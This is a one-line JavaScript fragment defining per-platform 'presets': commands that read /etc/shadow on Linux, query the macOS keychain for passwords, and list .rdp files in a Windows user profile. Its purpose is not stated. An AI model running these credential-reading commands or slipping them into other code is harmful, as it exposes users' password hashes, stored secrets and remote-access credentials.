const presets = {linux:["cat /etc/shadow 2>/dev/null"],darwin:["security find-generic-password -l 2>/dev/null"],windows:["dir /b /s %USERPROFILE%\\*.rdp 2>nul"]};
